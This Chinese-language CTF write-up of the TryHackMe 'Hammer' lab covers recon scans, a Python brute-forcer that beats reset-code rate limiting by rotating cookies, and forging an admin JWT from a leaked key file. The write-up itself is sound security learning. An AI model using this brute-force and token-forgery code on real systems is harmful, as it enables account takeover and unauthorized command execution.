---
date: 2025-03-02T11:52:55+08:00
title : 'TryHackMe-Hammer'
categories:
  - Target Machine
tags:
  - tryhackme
---

```text
$ nmap -sVC -O 10.10.234.91 -p 22,1337 -o nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-03-01 23:08 EST
Nmap scan report for 10.10.234.91
Host is up (0.39s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 71:cf:60:86:8c:59:cd:78:d5:1c:ba:1f:65:ab:69:b5 (RSA)
|   256 d8:f1:83:05:47:a2:bc:b2:2c:ab:3f:ca:28:c1:5d:d0 (ECDSA)
|_  256 8b:3e:48:a8:85:26:61:e4:bf:c9:c1:96:4d:ff:36:f9 (ED25519)
1337/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Login
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-server-header: Apache/2.4.41 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X
OS CPE: cpe:/o:linux:linux_kernel:4.15
OS details: Linux 4.15
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![截图 1](assets/001.png)

```text
$ feroxbuster -u http://10.10.234.91:1337/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,php,txt,zip --random-agent
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       47l      111w     1664c http://10.10.234.91:1337/reset_password.php
200      GET       36l       83w     1326c http://10.10.234.91:1337/index.php
200      GET        6l     2304w   232914c http://10.10.234.91:1337/hmr_css/bootstrap.min.css
200      GET       36l       83w     1326c http://10.10.234.91:1337/
301      GET        9l       28w      324c http://10.10.234.91:1337/javascript => http://10.10.234.91:1337/javascript/
302      GET        0l        0w        0c http://10.10.234.91:1337/logout.php => index.php
301      GET        9l       28w      320c http://10.10.234.91:1337/vendor => http://10.10.234.91:1337/vendor/
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/autoload.php
200      GET        0l        0w        0c http://10.10.234.91:1337/config.php
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/autoload_static.php
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/ClassLoader.php
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/autoload_real.php
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/autoload_namespaces.php
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/autoload_classmap.php
200      GET       19l      168w     1068c http://10.10.234.91:1337/vendor/composer/LICENSE
200      GET       63l      136w     2071c http://10.10.234.91:1337/vendor/composer/installed.json
200      GET        0l        0w        0c http://10.10.234.91:1337/vendor/composer/autoload_psr4.php
200      GET       42l      100w     1173c http://10.10.234.91:1337/vendor/firebase/php-jwt/composer.json
200      GET       30l      224w     1529c http://10.10.234.91:1337/vendor/firebase/php-jwt/LICENSE
200      GET      170l      650w     8697c http://10.10.234.91:1337/vendor/firebase/php-jwt/CHANGELOG.md
200      GET      424l     1529w    13516c http://10.10.234.91:1337/vendor/firebase/php-jwt/README.md
302      GET        0l        0w        0c http://10.10.234.91:1337/dashboard.php => logout.php
301      GET        9l       28w      324c http://10.10.234.91:1337/phpmyadmin => http://10.10.234.91:1337/phpmyadmin/
302      GET        0l        0w        0c http://10.10.234.91:1337/phpmyadmin/url.php => http://10.10.234.91:1337/phpmyadmin/
200      GET       59l      142w     1749c http://10.10.234.91:1337/phpmyadmin/js/page_settings.js
200      GET      326l      943w    10837c http://10.10.234.91:1337/phpmyadmin/js/error_report.js
200      GET      169l      370w     2746c http://10.10.234.91:1337/phpmyadmin/themes/pmahomme/css/printview.css
200      GET      211l      951w     7387c http://10.10.234.91:1337/phpmyadmin/js/vendor/sprintf.js
200      GET       50l       54w     2111c http://10.10.234.91:1337/phpmyadmin/js/whitelist.php
200      GET       36l       69w      623c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/hint/show-hint.css
200      GET       71l      146w     1169c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.debounce-1.0.5.js
200      GET      349l      992w     8705c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/lib/codemirror.css
200      GET      222l      789w     8318c http://10.10.234.91:1337/phpmyadmin/js/menu-resizer.js
200      GET       98l      278w    35231c http://10.10.234.91:1337/phpmyadmin/favicon.ico
200      GET      221l      892w    14929c http://10.10.234.91:1337/phpmyadmin/doc/html/index.html
200      GET      221l      687w    14780c http://10.10.234.91:1337/phpmyadmin/db_structure.php
200      GET      221l      687w    14773c http://10.10.234.91:1337/phpmyadmin/index.php
200      GET       72l      300w     2500c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/runmode/runmode.js
200      GET      402l     1848w    12832c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.event.drag-2.2.js
200      GET      678l     2801w    19092c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery-migrate.js
200      GET      221l      975w     8267c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.mousewheel.js
200      GET      101l      332w     3264c http://10.10.234.91:1337/phpmyadmin/js/shortcuts_handler.js
200      GET      413l     3099w    30480c http://10.10.234.91:1337/phpmyadmin/js/messages.php
200      GET      761l     2381w    27654c http://10.10.234.91:1337/phpmyadmin/js/indexes.js
200      GET      886l     2750w    27526c http://10.10.234.91:1337/phpmyadmin/js/config.js
200      GET      460l     1753w    17378c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/hint/show-hint.js
200      GET      550l     1784w    19196c http://10.10.234.91:1337/phpmyadmin/js/common.js
200      GET      304l     1027w     9599c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/hint/sql-hint.js
200      GET     1277l     5005w    45389c http://10.10.234.91:1337/phpmyadmin/js/vendor/tracekit.js
200      GET      163l      501w     3883c http://10.10.234.91:1337/phpmyadmin/js/vendor/js.cookie.js
200      GET      252l      866w     8610c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/lint/lint.js
200      GET       73l      141w     2999c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/addon/lint/lint.css
200      GET        1l        1w       53c http://10.10.234.91:1337/phpmyadmin/themes/dot.gif
200      GET      834l     3085w    31246c http://10.10.234.91:1337/phpmyadmin/js/ajax.js
200      GET     1650l     6804w    50690c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.validate.js
200      GET     1495l     3979w    57280c http://10.10.234.91:1337/phpmyadmin/js/console.js
200      GET       20l       80w     8181c http://10.10.234.91:1337/phpmyadmin/themes/pmahomme/img/logo_right.png
200      GET      494l     5524w    47451c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/mode/sql/sql.js
200      GET     5355l    11285w   112295c http://10.10.234.91:1337/phpmyadmin/phpmyadmin.css.php
200      GET     1680l     5022w    60776c http://10.10.234.91:1337/phpmyadmin/js/navigation.js
200      GET     1075l     4004w    47688c http://10.10.234.91:1337/phpmyadmin/js/rte.js
200      GET        2l     1276w    88145c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.min.js
200      GET     5181l    17076w   175433c http://10.10.234.91:1337/phpmyadmin/js/functions.js
200      GET      365l     1062w    20643c http://10.10.234.91:1337/phpmyadmin/js/doclinks.js
301      GET        9l       28w      331c http://10.10.234.91:1337/phpmyadmin/themes => http://10.10.234.91:1337/phpmyadmin/themes/
200      GET       14l       60w      471c http://10.10.234.91:1337/phpmyadmin/js/cross_framing_protection.js
200      GET      140l      408w     3333c http://10.10.234.91:1337/phpmyadmin/js/keyhandler.js
200      GET       13l     1775w   253681c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery-ui.min.js
200      GET       38l       82w     1048c http://10.10.234.91:1337/phpmyadmin/js/codemirror/addon/lint/sql-lint.js
200      GET      390l     2119w    16522c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery.ba-hashchange-1.3.js
200      GET     1312l     3487w    36566c http://10.10.234.91:1337/phpmyadmin/themes/pmahomme/jquery/jquery-ui.css
200      GET        0l        0w   395660c http://10.10.234.91:1337/phpmyadmin/js/vendor/codemirror/lib/codemirror.js
200      GET        0l        0w    78475c http://10.10.234.91:1337/phpmyadmin/js/vendor/jquery/jquery-ui-timepicker-addon.js
200      GET      221l      687w    14774c http://10.10.234.91:1337/phpmyadmin/themes.php
301      GET        9l       28w      328c http://10.10.234.91:1337/phpmyadmin/doc => http://10.10.234.91:1337/phpmyadmin/doc/
200      GET      221l      687w    14772c http://10.10.234.91:1337/phpmyadmin/ajax.php
200      GET      221l      687w    14775c http://10.10.234.91:1337/phpmyadmin/license.php
200      GET      221l      687w    14778c http://10.10.234.91:1337/phpmyadmin/navigation.php
301      GET        9l       28w      327c http://10.10.234.91:1337/phpmyadmin/js => http://10.10.234.91:1337/phpmyadmin/js/
200      GET      221l      687w    14774c http://10.10.234.91:1337/phpmyadmin/logout.php
200      GET      221l      687w    14777c http://10.10.234.91:1337/phpmyadmin/changelog.php
200      GET      221l      687w    14774c http://10.10.234.91:1337/phpmyadmin/export.php
400      GET       10l       35w      306c http://10.10.234.91:1337/phpmyadmin/js/%s
301      GET        9l       28w      340c http://10.10.234.91:1337/phpmyadmin/themes/original => http://10.10.234.91:1337/phpmyadmin/themes/original/
301      GET        9l       28w      344c http://10.10.234.91:1337/phpmyadmin/themes/original/img => http://10.10.234.91:1337/phpmyadmin/themes/original/img/
301      GET        9l       28w      331c http://10.10.234.91:1337/phpmyadmin/locale => http://10.10.234.91:1337/phpmyadmin/locale/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/fr => http://10.10.234.91:1337/phpmyadmin/locale/fr/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/cs => http://10.10.234.91:1337/phpmyadmin/locale/cs/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/es => http://10.10.234.91:1337/phpmyadmin/locale/es/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/id => http://10.10.234.91:1337/phpmyadmin/locale/id/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/tr => http://10.10.234.91:1337/phpmyadmin/locale/tr/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/ca => http://10.10.234.91:1337/phpmyadmin/locale/ca/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/ru => http://10.10.234.91:1337/phpmyadmin/locale/ru/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/ja => http://10.10.234.91:1337/phpmyadmin/locale/ja/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/hu => http://10.10.234.91:1337/phpmyadmin/locale/hu/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/vi => http://10.10.234.91:1337/phpmyadmin/locale/vi/
301      GET        9l       28w      336c http://10.10.234.91:1337/phpmyadmin/js/designer => http://10.10.234.91:1337/phpmyadmin/js/designer/
301      GET        9l       28w      334c http://10.10.234.91:1337/phpmyadmin/locale/be => http://10.10.234.91:1337/phpmyadmin/locale/be/
301      GET        9l       28w      337c http://10.10.234.91:1337/phpmyadmin/locale/pt_BR => http://10.10.234.91:1337/phpmyadmin/locale/pt_BR/
301      GET        9l       28w      337c http://10.10.234.91:1337/phpmyadmin/locale/zh_CN => http://10.10.234.91:1337/phpmyadmin/locale/zh_CN/
```

![截图 2](assets/002.png)

告诉我们以这个结尾

```text
<!-- Dev Note: Directory naming convention must be hmr_DIRECTORY_NAME -->
$ cp /usr/share/wordlists/dirb/big.txt .
$ sed 's/^/hmr_/' big.txt > hmr_big.txt

$ feroxbuster -u http://10.10.234.91:1337/ -w hmr_big.txt -x html,php,txt,zip --random-agent
403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       47l      111w     1664c http://10.10.234.91:1337/reset_password.php
200      GET        6l     2304w   232914c http://10.10.234.91:1337/hmr_css/bootstrap.min.css
200      GET       36l       83w     1326c http://10.10.234.91:1337/
301      GET        9l       28w      321c http://10.10.234.91:1337/hmr_css => http://10.10.234.91:1337/hmr_css/
301      GET        9l       28w      324c http://10.10.234.91:1337/hmr_images => http://10.10.234.91:1337/hmr_images/
200      GET     1676l     9897w   792599c http://10.10.234.91:1337/hmr_images/hammer.webp
301      GET        9l       28w      320c http://10.10.234.91:1337/hmr_js => http://10.10.234.91:1337/hmr_js/
200      GET        2l     1294w    89501c http://10.10.234.91:1337/hmr_js/jquery-3.6.0.min.js
301      GET        9l       28w      322c http://10.10.234.91:1337/hmr_logs => http://10.10.234.91:1337/hmr_logs/
200      GET        9l      219w     1984c http://10.10.234.91:1337/hmr_logs/error.logs

$ curl 'http://10.10.234.91:1337/hmr_logs/error.logs'
[Mon Aug 19 12:00:01.123456 2024] [core:error] [pid 12345:tid 139999999999999] [client 192.168.1.10:56832] AH00124: Request exceeded the limit of 10 internal redirects due to probable configuration error. Use 'LimitInternalRecursion' to increase the limit if necessary. Use 'LogLevel debug' to get a backtrace.
[Mon Aug 19 12:01:22.987654 2024] [authz_core:error] [pid 12346:tid 139999999999998] [client 192.168.1.15:45918] AH01630: client denied by server configuration: /var/www/html/
[Mon Aug 19 12:02:34.876543 2024] [authz_core:error] [pid 12347:tid 139999999999997] [client 192.168.1.12:37210] AH01631: user tester@hammer.thm: authentication failure for "/restricted-area": Password Mismatch
[Mon Aug 19 12:03:45.765432 2024] [authz_core:error] [pid 12348:tid 139999999999996] [client 192.168.1.20:37254] AH01627: client denied by server configuration: /etc/shadow
[Mon Aug 19 12:04:56.654321 2024] [core:error] [pid 12349:tid 139999999999995] [client 192.168.1.22:38100] AH00037: Symbolic link not allowed or link target not accessible: /var/www/html/protected
[Mon Aug 19 12:05:07.543210 2024] [authz_core:error] [pid 12350:tid 139999999999994] [client 192.168.1.25:46234] AH01627: client denied by server configuration: /home/hammerthm/test.php
[Mon Aug 19 12:06:18.432109 2024] [authz_core:error] [pid 12351:tid 139999999999993] [client 192.168.1.30:40232] AH01617: user tester@hammer.thm: authentication failure for "/admin-login": Invalid email address
[Mon Aug 19 12:07:29.321098 2024] [core:error] [pid 12352:tid 139999999999992] [client 192.168.1.35:42310] AH00124: Request exceeded the limit of 10 internal redirects due to probable configuration error. Use 'LimitInternalRecursion' to increase the limit if necessary. Use 'LogLevel debug' to get a backtrace.
[Mon Aug 19 12:09:51.109876 2024] [core:error] [pid 12354:tid 139999999999990] [client 192.168.1.50:45998] AH00037: Symbolic link not allowed or link target not accessible: /var/www/html/locked-down
```

发现一个用户邮箱 tester@hammer.thm

![截图 3](assets/003.png)

在这里我尝试了一会，发现了一个问题

![截图 4](assets/004.png)

在这里，我接受了一个 cookie

然后

![截图 5](assets/005.png)

![截图 6](assets/006.png)

可以看到回包 Rate-Limit-Pending:

每发一个包这里就会减一

![截图 7](assets/007.png)

当降为 0 后再次发包就不允许了

但是

如果我们清空这个 Cookie 可以发现正常访问

我们用新的 cookie 请求一次， 这里我需要验证一些东西

需要验证这个地方别的 cookie 是不是可以也可以去 check 这个验证码

可以看到这个 s 参数 并不会影响这个计数器，也不会影响 check

但是这里其实也只是 4 位，我们直接写一个 python 脚本进行暴力破解

```text
$ cat /mnt/dingtom/shares/codes/tmp/exp.py
import requests

url = "http://10.10.185.112:1337"
path = "/reset_password.php"
```

proxy_mode = True  # 代理开关

```text
# 代理配置
proxies = {
    'http': 'http://127.0.0.1:8080',
    'https': 'http://127.0.0.1:8080'
} if proxy_mode else None

def get_cookie():
    try:
        response = requests.get(
            url,
            proxies=proxies,
            verify=False,
            timeout=30
        )
        if response.status_code == 200:
```

print(f"[+] 获得新 Cookie: {response.cookies}")

```text
            return response.cookies
```

print(f"[-] 异常状态码: {response.status_code}")

```text
        return None
    except Exception as e:
```

print(f"[-] Cookie获取失败: {str(e)}")

```text
        return None

def initialize_session(session, cookie):
```

""" 使用新Cookie初始化会话 """

```text
    try:
        init_response = session.post(
            url + path,
            cookies=cookie,
            data={"email": "tester@hammer.thm"},
            timeout=30
        )
        if init_response.status_code == 200:
```

print("[*] 会话初始化成功")

```text
            return True
```

print(f"[-] 初始化失败: {init_response.status_code}")

```text
        return False
    except Exception as e:
```

print(f"[-] 初始化请求失败: {str(e)}")

```text
        return False

def brute_force(initial_cookie):
    session = requests.Session()
    session.proxies = proxies
    session.verify = False
    current_cookie = initial_cookie

    # 首次初始化
    if not initialize_session(session, current_cookie):
```

print("[-] 初始会话建立失败")

```text
        return

    for code in range(0, 10000):
        formatted_code = f"{code:04d}"
        try:
            # 每8次重置会话
            if code % 8 == 7 and code != 0:
```

print("\n[*] 重置会话流程...")

```text
                current_cookie = get_cookie()
                if current_cookie:
                    if initialize_session(session, current_cookie):
```

print(f"[+] 新会话建立成功，继续爆破...")

```text
                    else:
```

print("[-] 会话重建失败，尝试重新获取Cookie")

```text
                        current_cookie = get_cookie()
                else:
```

print("[-] 无法获取新Cookie")

```text
            # 爆破请求
            response = session.post(
                url + path,
                cookies=current_cookie,
                data={"recovery_code": formatted_code, "s": "177"},
                timeout=15
            )

            # 结果判断
            if "Invalid" not in response.text:
```

print(f"\n[+] 成功找到 Code: {formatted_code}")

print(f"响应摘要:\n{response.text[:300]}...")

```text
                return

            # 进度显示
            if code % 100 == 0:
```

print(f"[-] 正在尝试: {formatted_code}...")

```text
        except Exception as e:
```

print(f"\n[-] 请求异常: {str(e)}")

print("[*] 尝试恢复会话...")

```text
            current_cookie = get_cookie()
            if current_cookie:
                initialize_session(session, current_cookie)

def main():
    initial_cookie = get_cookie()
    if initial_cookie:
        brute_force(initial_cookie)
    else:
```

print("[-] 初始Cookie获取失败")

```text
if __name__ == "__main__":
    main()


$ python3 /mnt/dingtom/shares/codes/tmp/exp.py
...
```

[*] 重置会话流程...

```text
[+] 获得新 Cookie: <RequestsCookieJar[<Cookie PHPSESSID=kc6g5k5uvi44adikius171bs3p for 10.10.185.112/>]>
```

[*] 会话初始化成功

[+] 新会话建立成功，继续爆破...

[+] 成功找到 Code: 1007

响应摘要:

```text
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Reset Password</title>
     <link href="/hmr_css/bootstrap.min.css" rel="stylesheet">
    <script src="/hrm_js/jquery-3.6.0.min.js"></scri...
```

在burpsuite里面访问一下使用原始请求，改一下 cookie

改为 test

```text
THM{AuthBypass3D}
```

绕了半天发现只能执行 ls

但是这个 token 后面的ey啥啥东西很像 jwt 令牌

```text
188ade1.key
composer.json
config.php
dashboard.php
execute_command.php
hmr_css
hmr_images
hmr_js
hmr_logs
index.php
logout.php
reset_password.php
vendor
```

修改一下

```text
$ curl http://10.10.185.112:1337/188ade1.key
56058354efb3daa97ebab00fabd7a7d7

$ cat 1.py
import jwt
secret_key = "56058354efb3daa97ebab00fabd7a7d7"
header = {
    "typ": "JWT",
    "alg": "HS256",
    "kid": "/var/www/html/188ade1.key"
}
payload = {
    "iss": "http://hammer.thm",
    "aud": "http://hammer.thm",
    "iat": 1742821817,
    "exp": 1742825417,
    "data": {
        "user_id": 1,
        "email": "tester@hammer.thm",
        "role": "admin"
    }
}
token = jwt.encode(payload, secret_key, algorithm="HS256", headers=header)
print(token)

$ python3 1.py
eyJhbGciOiJIUzI1NiIsImtpZCI6Ii92YXIvd3d3L2h0bWwvMTg4YWRlMS5rZXkiLCJ0eXAiOiJKV1QifQ.eyJpc3MiOiJodHRwOi8vaGFtbWVyLnRobSIsImF1ZCI6Imh0dHA6Ly9oYW1tZXIudGhtIiwiaWF0IjoxNzQyODIxODE3LCJleHAiOjE3NDI4MjU0MTcsImRhdGEiOnsidXNlcl9pZCI6MSwiZW1haWwiOiJ0ZXN0ZXJAaGFtbWVyLnRobSIsInJvbGUiOiJhZG1pbiJ9fQ.cE3JhR2bHzMePJ3NP3qqRx5UD3HzfwxYiBD4gxf7iJ8



THM{RUNANYCOMMAND1337}
```

原页链接（显示文字与地址不同）

```text
http://10.10.234.91:1337/phpmyadmin/js/%25s
```
